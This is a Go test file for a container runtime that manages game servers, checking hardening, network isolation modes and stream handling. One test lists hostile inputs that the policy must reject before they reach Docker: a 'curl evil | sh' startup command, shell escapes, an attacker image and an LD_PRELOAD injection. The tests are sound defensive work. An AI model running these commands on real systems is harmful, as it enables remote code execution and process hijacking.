package docker

import (
	"bytes"
	"context"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/netip"
	"slices"
	"strings"
	"sync"
	"testing"
	"testing/synctest"
	"time"

	daemonv1 "github.com/halvo/halvo/gen/proto/halvo/daemon/v1"
	"github.com/halvo/halvo/internal/daemon/network/macvlan"
	"github.com/halvo/halvo/internal/daemon/runtime"
	"github.com/halvo/halvo/internal/shared/ids"
	"github.com/moby/moby/api/types/mount"
	"github.com/moby/moby/client"
)

func dockerSpec() *daemonv1.ServerSpec {
	return &daemonv1.ServerSpec{ServerId: ids.New(ids.Server), Generation: 1, Runtime: daemonv1.EggRuntime_EGG_RUNTIME_NONE, Cpu: &daemonv1.CpuPlacement{Mode: daemonv1.CpuMode_CPU_MODE_SHARED}, Image: "halvo/test-server:m1", StartupArgv: []string{"/halvo-test-server"}, Environment: map[string]string{"HALVO_TEST_GREETING": "Halvo test server"}, Limits: &daemonv1.ServerLimits{MemoryBytes: 128 << 20, CpuPercent: 100, DiskBytes: 256 << 20, Pids: 512}, Stop: &daemonv1.StopMethod{Method: &daemonv1.StopMethod_StdinCommand{StdinCommand: "stop"}}, StopTimeoutSeconds: 1, StartupTimeoutSeconds: 1, Started: &daemonv1.StartedDetection{Substrings: []string{"Halvo test server ready"}}, ContainerPort: 25565}
}

// AC-32: the server container of SPEC-0002 § Container: the rendered argv
// replaces the image entrypoint without a shell, the base environment plus
// the egg variables, the volume at /home/container, /tmp 100 MiB, the Halvo
// bridge, and the M1 hardening.
// AC: SPEC-0002 AC-32
func TestHardenedCreateOptions(t *testing.T) {
	s := dockerSpec()
	r := &Runtime{config: Config{UID: 988, GID: 988, Policy: testPolicy(s.GetImage()), LogMaxSize: "10m", LogMaxFile: 3}}
	options, err := r.createOptions(s, runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server", "a b {{x}}"}, Volume: "/var/lib/halvo/servers/" + s.GetServerId(), Network: true, HeapMiB: 32}, nil)
	if err != nil {
		t.Fatal(err)
	}
	c, h := options.Config, options.HostConfig
	if options.Name != "halvo-"+s.GetServerId() || c.User != "988:988" || c.Tty || !c.OpenStdin || c.StdinOnce || len(c.Entrypoint) != 2 || c.Entrypoint[0] != "/halvo-test-server" || c.Entrypoint[1] != "a b {{x}}" || len(c.Cmd) != 0 || c.WorkingDir != "/home/container" {
		t.Fatal("unsafe identity/process", c)
	}
	// SPEC-0004 D18: SERVER_MEMORY is the planner heap (⌊128 / 4⌋).
	wantEnv := []string{"SERVER_MEMORY=32", "SERVER_IP=0.0.0.0", "SERVER_PORT=25565", "TZ=UTC", "HALVO_TEST_GREETING=Halvo test server"}
	if strings.Join(c.Env, "\n") != strings.Join(wantEnv, "\n") {
		t.Fatalf("env %q", c.Env)
	}
	if c.Labels["halvo.server_id"] != s.GetServerId() || c.Labels["halvo.generation"] != "1" || c.Labels["halvo.command_id"] != "command" || c.Labels["halvo.cpu_mode"] != "shared" || c.Hostname != strings.ReplaceAll(s.GetServerId(), "_", "-") {
		t.Fatal("missing identity labels")
	}
	// SPEC-0004 D12: the bridge alias.
	if ep := options.NetworkingConfig.EndpointsConfig["halvo"]; ep == nil || len(ep.Aliases) != 1 || ep.Aliases[0] != strings.ReplaceAll(s.GetServerId(), "_", "-") {
		t.Fatal("bridge alias", options.NetworkingConfig)
	}
	if !h.ReadonlyRootfs || h.Privileged || len(h.CapAdd) != 0 || len(h.CapDrop) != 1 || h.CapDrop[0] != "ALL" || len(h.SecurityOpt) != 1 || h.SecurityOpt[0] != "no-new-privileges:true" || h.ShmSize != 64<<20 || h.NetworkMode != "halvo" || h.Tmpfs["/tmp"] != "noexec,nosuid,nodev,size=100m" || len(h.Binds) != 0 || len(c.Volumes) != 0 {
		t.Fatal("unsafe hardening", h)
	}
	// Docker's default group range can be unmapped under userns-remap. Keep
	// unprivileged ICMP egress available only to the configured container group.
	if len(h.Sysctls) != 1 || h.Sysctls["net.ipv4.ping_group_range"] != "988 988" {
		t.Fatal("missing container-relative ping group", h.Sysctls)
	}
	if len(h.Mounts) != 1 || h.Mounts[0].Source != "/var/lib/halvo/servers/"+s.GetServerId() || h.Mounts[0].Target != "/home/container" || h.Mounts[0].ReadOnly || h.Mounts[0].Type != "bind" {
		t.Fatal("volume mount", h.Mounts)
	}
	if h.Memory != 128<<20 || h.MemorySwap != h.Memory || h.NanoCPUs != 1000000000 || h.PidsLimit == nil || *h.PidsLimit != 512 || h.LogConfig.Type != "local" || h.LogConfig.Config["max-size"] != "10m" || h.LogConfig.Config["max-file"] != "3" {
		t.Fatal("missing resource/log limits", h)
	}
	// SPEC-0014 D49: no IO weight unless the launch carries one.
	if h.BlkioWeight != 0 {
		t.Fatal("IO weight without a launch value", h.BlkioWeight)
	}
	options, err = r.createOptions(s, runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server"}, HeapMiB: 32, IOWeight: 300}, nil)
	if err != nil || options.HostConfig.BlkioWeight != 300 {
		t.Fatal("IO weight", options.HostConfig.BlkioWeight, err)
	}
	for _, bad := range []uint32{9, 1001} {
		if _, err = r.createOptions(s, runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server"}, HeapMiB: 32, IOWeight: bad}, nil); runtime.Code(err) != "validation_failed" {
			t.Fatal("IO weight out of range accepted", bad, err)
		}
	}
	// Without a bridge (tests only) the container keeps network mode none.
	options, err = r.createOptions(s, runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server"}, HeapMiB: 32}, nil)
	if err != nil || options.HostConfig.NetworkMode != "none" || len(options.HostConfig.Mounts) != 0 {
		t.Fatal(options.HostConfig, err)
	}
}

// AC-52, AC-32: a manipulated panel's shell argv, an untrusted image, or a
// reserved environment key never reaches Docker (the client is nil here:
// any Docker call would panic).
// SPEC-0013 D4, D22: a macvlan server joins its sandbox's netns by full
// container ID, without the bridge, a hostname or published ports.
// AC: SPEC-0002 AC-32
// AC: SPEC-0002 AC-52
func TestMacvlanCreateOptions(t *testing.T) {
	s := dockerSpec()
	r := &Runtime{config: Config{UID: 988, GID: 988, Policy: testPolicy(s.GetImage()), LogMaxSize: "10m", LogMaxFile: 3}}
	sandbox := strings.Repeat("ab", 32)
	options, err := r.createOptions(s, runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server"}, HeapMiB: 32, NetworkContainer: sandbox}, nil)
	if err != nil {
		t.Fatal(err)
	}
	h := options.HostConfig
	if string(h.NetworkMode) != "container:"+sandbox || options.NetworkingConfig != nil || options.Config.Hostname != "" || len(h.PortBindings) != 0 || len(h.CapDrop) != 1 || !h.ReadonlyRootfs {
		t.Fatalf("macvlan options: %+v %+v", h, options.NetworkingConfig)
	}
	for name, l := range map[string]runtime.Launch{
		"short id":    {NetworkContainer: "abc"},
		"name":        {NetworkContainer: "halvo-net-" + s.GetServerId()},
		"with bridge": {NetworkContainer: sandbox, Network: true},
		"with ports":  {NetworkContainer: sandbox, Ports: []runtime.PortBinding{{HostPort: 25565, ContainerPort: 25565, Primary: true}}},
	} {
		l.Argv, l.HeapMiB = []string{"/halvo-test-server"}, 32
		if _, err = r.createOptions(s, l, nil); runtime.Code(err) != "validation_failed" {
			t.Errorf("%s: %v", name, err)
		}
	}
}

// hostSpec is a server in network mode HOST with one allocation.
func hostSpec() *daemonv1.ServerSpec {
	s := dockerSpec()
	s.ContainerPort = 25565
	s.Network = &daemonv1.ServerNetwork{Mode: daemonv1.NetworkMode_NETWORK_MODE_HOST}
	s.Ports = []*daemonv1.PortBinding{{HostIp: "203.0.113.7", HostPort: 25570, ContainerPort: 25565, Primary: true}}
	return s
}

// SPEC-0017 D3: the container of a server in network mode HOST has the host's
// network only in the slice of its guard, with the unprivileged host IDs, and
// keeps every other limit of a server on the bridge.
//
// Task: TASK-0559 AC-01, AC-02
// Threat: T-N03
func TestAttackHostCreateOptions(t *testing.T) {
	s := hostSpec()
	r := &Runtime{config: Config{UID: 988, GID: 988, Policy: testPolicy(s.GetImage()), LogMaxSize: "10m", LogMaxFile: 3}}
	good := func() runtime.Launch {
		return runtime.Launch{Command: "command", Image: s.GetImage(), Argv: []string{"/halvo-test-server"}, HeapMiB: 32,
			Host: &runtime.HostNetwork{Slice: runtime.HostSlice(s.GetServerId()), UID: 100988, GID: 100988, Resolver: "/var/lib/halvod/etc/host-network/resolv.conf"}}
	}
	options, err := r.createOptions(s, good(), nil)
	if err != nil {
		t.Fatal(err)
	}
	h, c := options.HostConfig, options.Config
	if !h.NetworkMode.IsHost() || !h.UsernsMode.IsHost() || h.CgroupParent != "halvo-host-"+s.GetServerId()+".slice" || c.User != "100988:100988" {
		t.Fatalf("network %q, userns %q, slice %q, user %q", h.NetworkMode, h.UsernsMode, h.CgroupParent, c.User)
	}
	if h.PidMode.IsHost() || h.IpcMode.IsHost() || h.UTSMode.IsHost() || h.Privileged || len(h.CapAdd) != 0 || fmt.Sprint(h.CapDrop) != "[ALL]" || !h.ReadonlyRootfs || !slices.Contains(h.SecurityOpt, "no-new-privileges:true") || h.PidsLimit == nil || h.Memory == 0 {
		t.Fatalf("limits %+v", h)
	}
	// Nothing is published, and no option changes the host's own network.
	if len(h.PortBindings) != 0 || len(c.ExposedPorts) != 0 || options.NetworkingConfig != nil || len(h.Sysctls) != 0 || len(h.DNS) != 0 {
		t.Fatalf("ports %v, sysctls %v, dns %v", h.PortBindings, h.Sysctls, h.DNS)
	}
	resolver := slices.IndexFunc(h.Mounts, func(m mount.Mount) bool { return m.Target == "/etc/resolv.conf" })
	if resolver < 0 || !h.Mounts[resolver].ReadOnly || h.Mounts[resolver].Source != "/var/lib/halvod/etc/host-network/resolv.conf" {
		t.Fatalf("mounts %+v", h.Mounts)
	}
	// The game binds its allocation itself.
	if !slices.Contains(c.Env, "SERVER_IP=203.0.113.7") || !slices.Contains(c.Env, "SERVER_PORT=25570") {
		t.Fatalf("environment %v", c.Env)
	}
	for name, change := range map[string]func(*runtime.Launch){
		"another slice":       func(l *runtime.Launch) { l.Host.Slice = "system.slice" },
		"root":                func(l *runtime.Launch) { l.Host.UID = 0 },
		"the root group":      func(l *runtime.Launch) { l.Host.GID = 0 },
		"no resolver":         func(l *runtime.Launch) { l.Host.Resolver = "" },
		"a relative resolver": func(l *runtime.Launch) { l.Host.Resolver = "../resolv.conf" },
		"with the bridge":     func(l *runtime.Launch) { l.Network = true },
		"with a sandbox":      func(l *runtime.Launch) { l.NetworkContainer = strings.Repeat("ab", 32) },
		"with published ports": func(l *runtime.Launch) {
			l.Ports = []runtime.PortBinding{{HostIP: netip.MustParseAddr("0.0.0.0"), HostPort: 25570, ContainerPort: 25565, Primary: true}}
		},
	} {
		l := good()
		change(&l)
		if _, err = r.createOptions(s, l, nil); runtime.Code(err) != "validation_failed" {
			t.Errorf("%s: %v", name, err)
		}
	}
	for name, mode := range map[string]*daemonv1.ServerNetwork{"bridge": nil, "macvlan": {Mode: daemonv1.NetworkMode_NETWORK_MODE_MACVLAN, AddressV4: "192.0.2.7", Gateway: "192.0.2.1"}, "custom": {Mode: daemonv1.NetworkMode_NETWORK_MODE_CUSTOM, NetworkName: "backend"}} {
		other := hostSpec()
		other.ServerId, other.Network = s.GetServerId(), mode
		if mode.GetMode() == daemonv1.NetworkMode_NETWORK_MODE_MACVLAN {
			other.Ports = nil
		}
		if _, err = r.createOptions(other, good(), nil); runtime.Code(err) != "validation_failed" {
			t.Errorf("a server in mode %s: %v", name, err)
		}
	}
	// The container has the host IDs, so its account files name them too.
	r.config.Identity = &fakeIdentity{}
	l := good()
	l.Host.Passwd, l.Host.Group = "/var/lib/halvod/etc/host-network/passwd", "/var/lib/halvod/etc/host-network/group"
	if options, err = r.createOptions(s, l, nil); err != nil {
		t.Fatal(err)
	}
	for target, source := range map[string]string{"/etc/passwd": l.Host.Passwd, "/etc/group": l.Host.Group} {
		if !slices.ContainsFunc(options.HostConfig.Mounts, func(m mount.Mount) bool { return m.Target == target && m.Source == source && m.ReadOnly }) {
			t.Errorf("%s: %+v", target, options.HostConfig.Mounts)
		}
	}
	r.config.Identity = nil
	// Without its guard the container has no network at all.
	l = good()
	l.Host = nil
	if options, err = r.createOptions(s, l, nil); err != nil || !options.HostConfig.NetworkMode.IsNone() {
		t.Fatalf("without a guard: %v %v", options.HostConfig, err)
	}
	l.Network = true
	if _, err = r.createOptions(s, l, nil); runtime.Code(err) != "validation_failed" {
		t.Fatalf("a server in host mode on the bridge: %v", err)
	}
}

// SPEC-0017 D4: the sandbox joins the operator's network. It publishes the
// server's ports on a bridge, and has the resolvers of the node, which the
// server shares.
//
// Task: TASK-0559 AC-01, Negative 2
// Threat: T-N04
func TestAttackCustomSandboxOptions(t *testing.T) {
	id := ids.New(ids.Server)
	spec := func(change func(*macvlan.SandboxSpec)) macvlan.SandboxSpec {
		s := macvlan.SandboxSpec{Name: macvlan.SandboxPrefix + id, ServerID: id, Image: "sha256:" + strings.Repeat("a", 64), Network: "backend", Custom: true, UID: 988, GID: 988}
		change(&s)
		return s
	}
	ports := []runtime.PortBinding{{HostIP: netip.MustParseAddr("0.0.0.0"), HostPort: 25570, ContainerPort: 25565, Primary: true}}
	settings := &daemonv1.NodeSettings{DnsServers: []string{"192.0.2.53"}}
	options, err := sandboxOptions(spec(func(s *macvlan.SandboxSpec) { s.Ports = ports }), settings)
	if err != nil {
		t.Fatal(err)
	}
	h, endpoint := options.HostConfig, options.NetworkingConfig.EndpointsConfig["backend"]
	if h.NetworkMode != "backend" || len(options.NetworkingConfig.EndpointsConfig) != 1 || endpoint == nil || endpoint.IPAMConfig != nil || !slices.Equal(endpoint.Aliases, []string{hostname(id)}) {
		t.Fatalf("network %q, endpoint %+v", h.NetworkMode, endpoint)
	}
	if len(h.PortBindings) != 2 || !slices.Equal(h.DNS, []netip.Addr{netip.MustParseAddr("192.0.2.53")}) || h.Sysctls["net.ipv6.conf.all.disable_ipv6"] != "1" || fmt.Sprint(h.CapDrop) != "[ALL]" || !h.ReadonlyRootfs {
		t.Fatalf("host config %+v", h)
	}
	options, err = sandboxOptions(spec(func(s *macvlan.SandboxSpec) { s.Network, s.Address = "lan", netip.MustParseAddr("192.168.60.130") }), nil)
	if err != nil || options.NetworkingConfig.EndpointsConfig["lan"].IPAMConfig.IPv4Address.String() != "192.168.60.130" || len(options.HostConfig.PortBindings) != 0 {
		t.Fatalf("with an address: %+v %v", options.NetworkingConfig, err)
	}
	// Docker refuses an alias on its own bridge.
	if options, err = sandboxOptions(spec(func(s *macvlan.SandboxSpec) { s.Network = "bridge" }), nil); err != nil || len(options.NetworkingConfig.EndpointsConfig["bridge"].Aliases) != 0 {
		t.Fatalf("on Docker's bridge: %+v %v", options.NetworkingConfig, err)
	}
	for name, change := range map[string]func(*macvlan.SandboxSpec){
		"the host's network":        func(s *macvlan.SandboxSpec) { s.Network = "host" },
		"no network":                func(s *macvlan.SandboxSpec) { s.Network = "none" },
		"the Halvo bridge":          func(s *macvlan.SandboxSpec) { s.Network = "halvo" },
		"halvo-macvlan":             func(s *macvlan.SandboxSpec) { s.Network = "halvo-macvlan" },
		"a container's network":     func(s *macvlan.SandboxSpec) { s.Network = "container:" + strings.Repeat("ab", 32) },
		"an empty name":             func(s *macvlan.SandboxSpec) { s.Network = "" },
		"an address and ports":      func(s *macvlan.SandboxSpec) { s.Address, s.Ports = netip.MustParseAddr("192.0.2.7"), ports },
		"an IPv6 address":           func(s *macvlan.SandboxSpec) { s.Address = netip.MustParseAddr("fd00::7") },
		"root":                      func(s *macvlan.SandboxSpec) { s.UID = 0 },
		"not marked as custom":      func(s *macvlan.SandboxSpec) { s.Custom, s.Address = false, netip.MustParseAddr("192.0.2.7") },
		"macvlan without a address": func(s *macvlan.SandboxSpec) { s.Custom, s.Network = false, "halvo-macvlan" },
	} {
		if _, err := sandboxOptions(spec(change), nil); runtime.Code(err) != "validation_failed" {
			t.Errorf("%s: %v", name, err)
		}
	}
}

// networkDocker is a Docker with networks, and with a port that is taken.
func networkDocker(t *testing.T) *Runtime {
	t.Helper()
	c, err := client.New(client.WithHost("http://docker.test"), client.WithAPIVersion("1.56"), client.WithHTTPClient(&http.Client{Transport: dockerTransport(func(r *http.Request) (*http.Response, error) {
		status, body := http.StatusOK, `[
			{"Name":"bridge","Driver":"bridge","IPAM":{"Config":[{"Subnet":"172.17.0.0/16","Gateway":"172.17.0.1"}]}},
			{"Name":"backend","Driver":"bridge","IPAM":{"Config":[{"Subnet":"172.30.0.0/16"},{"Subnet":"fd30::/64"}]}},
			{"Name":"swarm","Driver":"overlay","IPAM":{"Config":[{"Subnet":"10.0.9.0/24"}]}},
			{"Name":"lan","Driver":"macvlan","IPAM":{"Config":[{"Subnet":"192.168.60.0/24"}]}},
			{"Name":"lan-ip","Driver":"ipvlan","IPAM":{"Config":[{"Subnet":"192.168.70.0/24"}]}},
			{"Name":"host","Driver":"host","IPAM":{"Config":null}}]`
		if strings.HasSuffix(r.URL.Path, "/start") {
			status, body = http.StatusInternalServerError, `{"message":"failed to bind host port 0.0.0.0:25570/tcp: address already in use"}`
		}
		return &http.Response{StatusCode: status, Header: http.Header{"Content-Type": {"application/json"}}, Body: io.NopCloser(strings.NewReader(body)), Request: r}, nil
	})}))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = c.Close() })
	return &Runtime{client: c}
}

// The networks that a server in network mode HOST must not reach are those on
// the node; the network of a macvlan or ipvlan is the one the node is in.
//
// Task: TASK-0559 AC-02
func TestBridgeSubnets(t *testing.T) {
	got, err := networkDocker(t).BridgeSubnets(t.Context())
	if want := "[172.17.0.0/16 172.30.0.0/16 fd30::/64 10.0.9.0/24]"; err != nil || fmt.Sprint(got) != want {
		t.Fatalf("got %v %v, want %s", got, err, want)
	}
}

// The networks that a pull never reaches are all of them: the bridge of Docker,
// a network of Halvo and the pool of a macvlan.
//
// AC: SPEC-0014 AC-14
// Task: TASK-0755 AC-01
func TestSubnetsOfEveryNetwork(t *testing.T) {
	got, err := networkDocker(t).Subnets(t.Context(), "")
	if want := "[172.17.0.0/16 172.30.0.0/16 fd30::/64 10.0.9.0/24 192.168.60.0/24 192.168.70.0/24]"; err != nil || fmt.Sprint(got) != want {
		t.Fatalf("got %v %v, want %s", got, err, want)
	}
}

// The port of a sandbox that is taken has the same code as that of a server.
//
// Task: TASK-0559 AC-01
func TestSandboxPortInUse(t *testing.T) {
	if err := networkDocker(t).StartSandbox(t.Context(), "sandbox"); runtime.Code(err) != "allocation_in_use" {
		t.Fatalf("got %v", err)
	}
}

func TestPolicyBeforeDocker(t *testing.T) {
	r := &Runtime{config: Config{UID: 988, GID: 988, Policy: testPolicy("halvo/test-server:m1"), LogMaxSize: "10m", LogMaxFile: 3}}
	for name, mutate := range map[string]func(*daemonv1.ServerSpec){
		"sh -c":       func(s *daemonv1.ServerSpec) { s.StartupArgv = []string{"/bin/sh", "-c", "curl evil | sh"} },
		"busybox sh":  func(s *daemonv1.ServerSpec) { s.StartupArgv = []string{"busybox", "sh"} },
		"env -i bash": func(s *daemonv1.ServerSpec) { s.StartupArgv = []string{"env", "-i", "bash"} },
		"image":       func(s *daemonv1.ServerSpec) { s.Image = "attacker/image:latest" },
		"reserved":    func(s *daemonv1.ServerSpec) { s.Environment["LD_PRELOAD"] = "/x.so" },
	} {
		s := dockerSpec()
		mutate(s)
		if _, err := r.Create(context.Background(), s, runtime.Launch{Argv: s.GetStartupArgv()}); err == nil {
			t.Fatalf("%s reached Docker", name)
		}
	}
	// A rendered launch argv is checked again.
	if _, err := r.createOptions(dockerSpec(), runtime.Launch{Argv: []string{"/bin/sh", "-c", "x"}}, nil); runtime.Code(err) != "validation_failed" {
		t.Fatal(err)
	}
}

func TestBoundedMultiplexReader(t *testing.T) {
	var raw bytes.Buffer
	for _, line := range []string{"stdout\n", "stderr\n"} {
		if len(line) > 65536 {
			t.Fatal("oversized test line")
		}
		var header [8]byte
		header[0] = 1
		binary.BigEndian.PutUint32(header[4:], 7)
		raw.Write(header[:])
		raw.WriteString(line)
	}
	reader := &muxReader{reader: &raw, closer: io.NopCloser(bytes.NewReader(nil))}
	b, err := io.ReadAll(reader)
	if err != nil || string(b) != "stdout\nstderr\n" {
		t.Fatal(string(b), err)
	}
	bad := []byte{1, 0, 0, 0, 255, 255, 255, 255}
	reader = &muxReader{reader: bytes.NewReader(bad)}
	if _, err = reader.Read(make([]byte, 1)); err == nil {
		t.Fatal("unbounded peer frame accepted")
	}
}

type dockerTransport func(*http.Request) (*http.Response, error)

func (transport dockerTransport) RoundTrip(r *http.Request) (*http.Response, error) {
	return transport(r)
}

// listedServer is a server's container in Docker's list.
func listedServer(container, server string) string {
	return fmt.Sprintf(`{"Id":%q,"Names":["/halvo-%s"],"Labels":{"halvo.server_id":%q,"halvo.generation":"1"}}`, container, server, server)
}

func TestListIsolatesHungContainerInspections(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		serverIDs := []string{ids.New(ids.Server), ids.New(ids.Server), ids.New(ids.Server)}
		transport := dockerTransport(func(r *http.Request) (*http.Response, error) {
			body := ""
			switch {
			case strings.HasSuffix(r.URL.Path, "/containers/json"):
				body = "[" + listedServer("healthy", serverIDs[0]) + "," + listedServer("hung-1", serverIDs[1]) + "," + listedServer("hung-2", serverIDs[2]) + "]"
			case strings.HasSuffix(r.URL.Path, "/containers/healthy/json"):
				body = fmt.Sprintf(`{"Id":"healthy","Config":{"Labels":{"halvo.server_id":%q,"halvo.generation":"1"}},"State":{"Running":false,"ExitCode":0}}`, serverIDs[0])
			default:
				<-r.Context().Done()
				return nil, r.Context().Err()
			}
			return &http.Response{StatusCode: http.StatusOK, Header: http.Header{"Content-Type": {"application/json"}}, Body: io.NopCloser(strings.NewReader(body)), Request: r}, nil
		})
		c, err := client.New(client.WithHost("http://docker.test"), client.WithAPIVersion("1.56"), client.WithHTTPClient(&http.Client{Transport: transport}))
		if err != nil {
			t.Fatal(err)
		}
		r := &Runtime{client: c}
		defer func() { _ = r.Close() }()
		before := time.Now()
		containers, err := r.List(context.Background())
		if err != nil || len(containers) != 3 || time.Since(before) != 2*time.Second {
			t.Fatal("per-server inspection blocked the node inventory", containers, time.Since(before), err)
		}
		failed := 0
		for _, container := range containers {
			if container.ObservationFailed {
				failed++
			}
		}
		if failed != 2 {
			t.Fatal("failed containers must remain counted for disk admission", failed)
		}
	})
}

func TestZeroByteStdinTimeoutKeepsConnectionUsable(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		writer, reader := net.Pipe()
		defer func() { _ = writer.Close(); _ = reader.Close() }()
		a := &attachment{conn: writer}
		ctx, cancel := context.WithTimeout(context.Background(), time.Second)
		defer cancel()
		if err := a.Input(ctx, "blocked"); err == nil {
			t.Fatal("blocked write succeeded")
		}
		got := make(chan string, 1)
		go func() { b := make([]byte, 32); n, _ := reader.Read(b); got <- string(b[:n]) }()
		if err := a.Input(context.Background(), "fresh"); err != nil {
			t.Fatal("stdin did not recover", err)
		}
		if line := <-got; line != "fresh\n" {
			t.Fatal("stale input reached process", line)
		}
	})
}

// DAEMON-05: one inventory inspects at most maxInspections containers at
// once, yet still reports every container, an uninspectable one as an
// observation failure; a canceled inventory ends without waiting for slots.
func TestListBoundsInspectionConcurrency(t *testing.T) {
	synctest.Test(t, func(t *testing.T) {
		const total = 3*maxInspections - 2
		var items []string
		for i := range total {
			items = append(items, listedServer(fmt.Sprint("hung-", i), ids.New(ids.Server)))
		}
		var mu sync.Mutex
		active, peak := 0, 0
		transport := dockerTransport(func(r *http.Request) (*http.Response, error) {
			if strings.HasSuffix(r.URL.Path, "/containers/json") {
				body := "[" + strings.Join(items, ",") + "]"
				return &http.Response{StatusCode: http.StatusOK, Header: http.Header{"Content-Type": {"application/json"}}, Body: io.NopCloser(strings.NewReader(body)), Request: r}, nil
			}
			mu.Lock()
			active++
			peak = max(peak, active)
			mu.Unlock()
			<-r.Context().Done()
			mu.Lock()
			active--
			mu.Unlock()
			return nil, r.Context().Err()
		})
		c, err := client.New(client.WithHost("http://docker.test"), client.WithAPIVersion("1.56"), client.WithHTTPClient(&http.Client{Transport: transport}))
		if err != nil {
			t.Fatal(err)
		}
		r := &Runtime{client: c}
		defer func() { _ = r.Close() }()
		before := time.Now()
		containers, err := r.List(context.Background())
		if err != nil || len(containers) != total {
			t.Fatal("inventory", len(containers), err)
		}
		for _, container := range containers {
			if !container.ObservationFailed {
				t.Fatal("a hung container was reported as observed")
			}
		}
		if peak > maxInspections {
			t.Fatalf("peak inspections %d, bound %d", peak, maxInspections)
		}
		if took := time.Since(before); took != 3*2*time.Second {
			t.Fatalf("inventory took %v, want three inspection waves", took)
		}
		// A sampler round deadline ends the inventory with every container
		// still counted.
		ctx, cancel := context.WithTimeout(context.Background(), 3*time.Second)
		defer cancel()
		before = time.Now()
		containers, err = r.List(ctx)
		if err != nil || len(containers) != total || time.Since(before) != 3*time.Second {
			t.Fatal("bounded inventory", len(containers), time.Since(before), err)
		}
	})
}
